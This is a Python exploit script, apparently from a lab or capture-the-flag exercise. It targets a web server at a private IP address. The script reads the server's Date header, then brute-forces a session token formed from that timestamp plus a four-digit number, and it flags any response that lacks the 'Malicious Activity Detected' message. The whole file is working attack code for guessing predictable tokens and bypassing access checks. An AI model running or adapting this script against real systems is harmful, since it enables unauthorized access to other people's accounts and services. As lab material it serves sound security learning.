
import requests
from email.utils import parsedate_to_datetime

# ==========================================
# CONFIGURATION
# ==========================================

URL = "http://10.0.1.1/"
TIME_WINDOW = 0  # Adjust to 1 to test adjacent seconds

# ==========================================
# INITIALIZE SESSION
# ==========================================

session = requests.Session()

print("[*] Initializing session...")

response = session.get(
    URL,
    params={"token": "1"},
    timeout=10
)

server_date = response.headers.get("Date")

if not server_date:
    print("[-] Server Date header not found.")
    raise SystemExit(1)

# ==========================================
# EXTRACT SERVER TIMESTAMP
# ==========================================

timestamp = int(
    parsedate_to_datetime(server_date).timestamp()
)

print(f"[+] Server timestamp: {timestamp}")
print(f"[+] PHPSESSID: {session.cookies.get('PHPSESSID')}")
print("[+] Initial response:", response.text[:200])

# ==========================================
# TOKEN TESTING
# ==========================================

print("\n[*] Starting token validation...")

found = False

for offset in range(-TIME_WINDOW, TIME_WINDOW + 1):

    current_timestamp = timestamp + offset

    print(f"\n[*] Testing timestamp: {current_timestamp}")

    for random_number in range(1000, 10000):

        token = f"{current_timestamp}{random_number}"

        try:
            result = session.get(
                URL,
                params={"token": token},
                timeout=10
            )

            if "Malicious Activity Detected" not in result.text:

                print("\n[+] DIFFERENT RESPONSE RECEIVED")
                print(f"[+] Candidate token: {token}")
                print(f"[+] HTTP Status: {result.status_code}")
                print(f"[+] Response:\n{result.text}")

                found = True
                break

        except requests.RequestException as error:
            print(f"[-] Request failed: {error}")
            raise SystemExit(1)

    if found:
        break

if not found:
    print("\n[-] No candidate produced a different response.")
